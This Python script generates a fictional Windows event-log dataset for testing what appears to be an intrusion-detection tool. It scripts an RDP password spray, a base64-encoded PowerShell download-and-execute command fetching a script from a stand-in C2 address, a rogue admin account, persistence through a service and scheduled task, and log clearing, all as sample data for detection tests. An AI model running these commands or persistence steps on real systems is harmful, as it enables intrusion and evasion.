"""Generate the synthetic sample dataset used in the README and tests.

The story (all fictional, all addresses from documentation ranges):
  * WS-FIN-01 has normal user activity, a legitimate software service install,
    and a user who mistypes a password twice.
  * 02:14 UTC an outside host (203.0.113.45, TEST-NET-3) sprays passwords over
    RDP against six accounts, then gets in as svc_backup.
  * The intruder runs encoded PowerShell, creates a local admin, installs a
    service and a scheduled task for persistence, then clears the Security log.
  * FS-01 shows three internal failed logons, which should NOT be flagged.

Run:  python samples/generate_sample.py > samples/compromise_story.jsonl
"""

import base64
import json
import sys
from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 12, 1, 1, 50, tzinfo=timezone.utc)
ATTACKER = "203.0.113.45"
C2 = "198.51.100.23"
records = {"WS-FIN-01": 52000, "FS-01": 88100}
out = []


def ev(minutes, event_id, computer="WS-FIN-01", channel="Security", seconds=0, **data):
    records[computer] += 1
    ts = BASE + timedelta(minutes=minutes, seconds=seconds)
    out.append({
        "timestamp": ts.strftime("%Y-%m-%dT%H:%M:%S.") + f"{ts.microsecond:06d}0Z",
        "event_id": event_id, "channel": channel, "computer": computer,
        "record_id": records[computer], "data": data,
    })


# --- normal morning activity ---------------------------------------------
ev(0, 4624, TargetUserName="jdoe", LogonType="2", IpAddress="-", TargetLogonId="0x3E7A1")
ev(1, 4688, SubjectUserName="jdoe", NewProcessName=r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
   CommandLine='"EXCEL.EXE" /e', ParentProcessName=r"C:\Windows\explorer.exe")
ev(3, 4625, TargetUserName="mlee", LogonType="2", IpAddress="-", WorkstationName="WS-FIN-01", Status="0xC000006D")
ev(3, 4625, seconds=20, TargetUserName="mlee", LogonType="2", IpAddress="-", WorkstationName="WS-FIN-01", Status="0xC000006D")
ev(4, 4624, TargetUserName="mlee", LogonType="2", IpAddress="-", WorkstationName="WS-FIN-01", TargetLogonId="0x3E9F0")
ev(6, 7045, channel="System", ServiceName="AdobeARMservice",
   ImagePath=r'"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe"', StartType="auto start")
ev(8, 4688, SubjectUserName="jdoe", NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
   CommandLine="powershell.exe Get-Date", ParentProcessName=r"C:\Windows\explorer.exe")

# FS-01: three internal failures. Below threshold, must not alert.
for i in range(3):
    ev(10, 4625, computer="FS-01", seconds=i * 15, TargetUserName="scanner", LogonType="3",
       IpAddress="10.0.20.15", Status="0xC000006A")

# --- password spray over RDP from the internet ---------------------------
accounts = ["administrator", "admin", "svc_backup", "jdoe", "guest", "test", "administrator"]
for i in range(14):
    ev(24, 4625, seconds=i * 8, TargetUserName=accounts[i % len(accounts)], LogonType="3",
       IpAddress=ATTACKER, IpPort=str(50000 + i), WorkstationName="kali", Status="0xC000006D")
ev(26, 4624, seconds=40, TargetUserName="svc_backup", LogonType="10", IpAddress=ATTACKER,
   WorkstationName="kali", TargetLogonId="0x7F2C11")
ev(26, 4672, seconds=41, SubjectUserName="svc_backup", PrivilegeList="SeBackupPrivilege SeDebugPrivilege")

# --- hands on keyboard ----------------------------------------------------
ev(28, 4688, SubjectUserName="svc_backup", NewProcessName=r"C:\Windows\System32\whoami.exe",
   CommandLine="whoami /all", ParentProcessName=r"C:\Windows\System32\cmd.exe")
payload = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2}/a.ps1')"
encoded = base64.b64encode(payload.encode("utf-16-le")).decode()
ev(29, 4688, SubjectUserName="svc_backup",
   NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
   CommandLine=f"powershell.exe -nop -w hidden -enc {encoded}", ParentProcessName=r"C:\Windows\System32\cmd.exe")
ev(30, 4720, SubjectUserName="svc_backup", TargetUserName="support_adm", TargetSid="S-1-5-21-1004-1104")
ev(30, 4732, seconds=30, SubjectUserName="svc_backup", TargetUserName="Administrators",
   MemberName="WS-FIN-01\\support_adm", MemberSid="S-1-5-21-1004-1104")
ev(32, 7045, channel="System", ServiceName="WinUpdateSvc", ImagePath=r"C:\ProgramData\winupd.exe",
   StartType="auto start", AccountName="LocalSystem")
ev(33, 4698, SubjectUserName="svc_backup", TaskName=r"\Microsoft\Windows\UpdateCheck",
   TaskContent=("<Task><Actions><Exec><Command>powershell.exe</Command>"
                r"<Arguments>-w hidden -f C:\Users\Public\upd.ps1</Arguments></Exec></Actions></Task>"))
ev(35, 1102, SubjectUserName="svc_backup", SubjectDomainName="WS-FIN-01")

for record in out:
    sys.stdout.write(json.dumps(record) + "\n")
# One damaged line, to show that bad input is reported instead of dropped.
sys.stdout.write('{"timestamp": "2026-12-01T02:26:00Z", "event_id": \n')
